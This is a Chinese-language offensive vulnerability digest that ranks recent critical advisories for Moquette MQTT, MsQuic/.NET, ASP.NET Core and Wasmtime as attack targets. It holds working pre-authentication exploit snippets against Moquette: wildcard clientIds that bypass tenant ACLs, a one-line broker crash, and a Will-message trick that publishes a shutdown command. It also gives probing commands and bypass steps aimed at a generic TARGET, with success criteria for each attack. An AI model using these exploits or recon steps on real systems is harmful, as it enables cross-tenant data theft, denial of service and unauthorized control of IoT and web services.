# 2026-11 MQTT / .NET / Rust 运行时高危批次（NuGet + Rust，60 天窗口）

> 来源：`fetch_ghsa_rest.py NUGET|RUST --since 60d --min-cvss 9.0`。
> 对账：`vuln_find` 对这 7 条只有模糊命中，**没有一条有可执行打法卡**。

## 一、Moquette MQTT broker 五连（CVSS 9.6，CVE-2026-85724，修 0.18.1）

**最重要的事实：moquette 默认允许匿名客户端连入**，所以下面每一条都是**预认证**可达。
审计者原话：这是内存安全的 JVM，天花板是「授权绕过 + DoS + 跨会话完整性」，**没有 RCE**（他自己没找到，也不声称有）。

### 1.1 Pattern-ACL 通配符注入（跨租户授权绕过，CWE-155 + CWE-863）

moquette 的 `PatternAuthenticator` 在展开 `%c`（clientId）/`%u`（username）时**不校验被替换的值里是否含 MQTT 通配符**。

```text
受害者租户 A 的 ACL：  sensor/%c/data  →  sensor/tenantA/data
攻击者连入时 clientId = "+"    →  ACL 变成 sensor/+/data
攻击者连入时 clientId = "#"    →  ACL 变成 sensor/#/data
```

于是攻击者能订阅/发布整个 `sensor/` 下所有租户的 topic。

**利用**（需匿名或任意账号可连）：

```python
import paho.mqtt.client as mqtt
c = mqtt.Client(client_id="+")          # ← 通配符当 clientId
c.connect("TARGET", 1883, 60)
c.subscribe("sensor/+/data")            # 现在 ACL 认为你有权
c.on_message = lambda cl, u, m: print(m.topic, m.payload)
c.loop_forever()
```

**判据**：能收到不属于自己的租户数据（topic 里出现别的 tenant id）。

### 1.2 clientId 含 `#` 触发 ACL sink NPE（High）

`clientId = "sensor/#/#"` → 展开后 `Topic.match` 在 `Topic.java:173` 拿到 null token → NPE。
**单条连接即可打挂 broker 的会话线程**，无需认证。

```bash
mosquitto_pub -h TARGET -p 1883 -i 'sensor/#/#' -t x -m y
```

### 1.3 Will 消息授权绕过（High）

`PostOffice.publishWill()` **不做** `canWrite` / reserved-topic 检查（普通 PUBLISH 会做）。
连上后设置 Last-Will 到任意 topic（包括 `$SYS/#`），断线时 broker 代你发布。

```python
c.will_set("admin/command", payload='{"cmd":"shutdown"}', qos=1)
c.connect("TARGET", 1883, 60)
c.disconnect()      # → broker 以自己身份发布到 admin/command
```

**打点**：任何「订阅方会执行 payload 内容」的工控/家居场景，Will 就是后门。

### 1.4 H2 durable 跨会话损坏（Medium）

`H2PersistentQueue` 用 `queue_` + clientId 命名表；clientId 取 `sensor_meta` 时会撞上 record sensor metadata 的 map → 破坏 head/tail。
**持久化 broker 被单个连接打坏队列，重启后仍在。**

### 1.5 认证类加载失败 → fail-open（Medium）

`Server.java:483-531`：`authenticator`/`authorizator` 类加载失败时回落到 `PermitAll` / `AcceptAll`。
**配置写错、依赖缺失、或者你让它加载失败（1.4 打坏类路径上的资源）→ 全部放行。**

### 1.6 资源型 DoS（Low）

无上限的 subscriptions / retained / in-flight / topic-alias / `BrokerInterceptor` 无界队列 → OOM；durable store 可被打满磁盘。

### 修复要点（0.18.1）

CONNECT 阶段拒绝 clientId/username 含 `+`/`#`；`%c`/`%u` 展开成字面 token；Will 走正常授权；加资源上限；H2 分命名空间 + 加载失败 fail-closed。

## 二、Microsoft QUIC 远程代码执行（CVSS 9.8，CWE-122 堆溢出，修 2.5.11-ci.159417053）

**无需认证、无需用户交互**：构造的 **IPv6 QUIC 包**直接打到 MSQuic 的 HTTP/3 路径，触发堆溢出。

- 影响：.NET 8.0 / 9.0 / 10.0 / 11 在 **Windows** 上的 `Microsoft.Native.Quic.MsQuic.Schannel`
- 前置：目标开了 HTTP/3（QUIC）监听 —— IIS/Kestrel 配了 `HttpProtocols.Http1AndHttp2AndHttp3` 或 `ListenAnyIP` + QUIC
- 探测：`nmap -sU -p 443 --script quic` 或直接发 QUIC Initial 看是否回 Version Negotiation
- 版本确认：`dotnet --list-runtimes`；包版本 `Microsoft.Native.Quic.MsQuic.Schannel`

**打点**：Windows + .NET + HTTP/3 = 这条。没有公开 PoC，需要从 patch diff 反推（`dotnet/runtime` 的对应 commit）。

## 三、ASP.NET Core Security Feature Bypass ×2

| CVE | CVSS | 修复版本 | 备注 |
|---|---|---|---|
| CVE-2026-88092 | 9.4 | Microsoft.AspNetCore.App.Runtime 8.0.32 | 安全特性绕过，MSRC 未给细节 |
| CVE-2026-70188 | 9.1 | 11.0.0-rc.2 | 同上，RC 通道 |

**为什么列出来**：ASP.NET Core 的「Security Feature Bypass」历史上多是 **DataProtection key 隔离失效**或 **antiforgery token 校验绕过**。拿到目标版本后走两条：

```bash
# 1. 版本判定
curl -sI https://TARGET/ | grep -i 'server\|x-aspnet'
dotnet --list-runtimes     # 有 shell 时

# 2. 若不是 8.0.32+ / 11.0.0-rc.2+，试 antiforgery 与 DataProtection
#    antiforgery: 拿一个有效 token 后改 __RequestVerificationToken 的作用域
#    DataProtection: 多实例/容器场景下 key ring 共享 → 一个实例的 cookie 可解另一个
```

**判据**：跨实例/cross-site 请求被接受且返回受保护资源。

## 四、Wasmtime Cranelift 两条（CVSS 9.9，修 36.0.19）

### 4.1 aarch64 后端跳到错误目标（GHSA-mghf-wjfp-p5xm）

Cranelift 在 **aarch64** 上编译某些分支时算出错误的跳转目标 → 执行流跑飞。
**后果**：Wasm 沙箱内的 guest 代码能跳到宿主不允许的位置 → 沙箱逃逸 / 任意代码执行。

### 4.2 bit-packing 静默溢出（GHSA-897f-g5gm-fmxm）

Cranelift 做位打包时整型溢出未检测 → 生成的机器码语义错误。
**后果**：同样的执行流跑飞，可被 guest 精确控制。

**打点**：任何嵌了 Wasmtime 的服务（插件系统、边缘计算、WAF 规则引擎、Cloudflare Workers 类自建）。

```bash
# 探版本
curl -s https://TARGET/ | grep -i wasmtime
# Rust 项目
grep -A2 'name = "wasmtime"' Cargo.lock
```

**利用面**：需要能提交 Wasm 模块（上传插件、用户自定义逻辑、FaaS 函数）。
**判据**：模块在 aarch64 宿主上执行后 `host` 侧内存被改写（需本地复现，无公开 PoC）。

## 五、本轮口径结论

```text
maven   60d = 5 条（30d 只有 2 条且 cvss=null）
nuget   60d = 3 条
rust    60d = 2 条
rubygems 30d/60d = 0 条  ← Ruby 生态在 GHSA 里几乎没数据
```

**Ruby 漏洞别查 GHSA**，走 `rubygems.org` + `OSV`：

```bash
curl -s https://api.osv.dev/v1/query \
  -d '{"package":{"name":"rails","ecosystem":"RubyGems"},"version":"7.0.0"}'
```
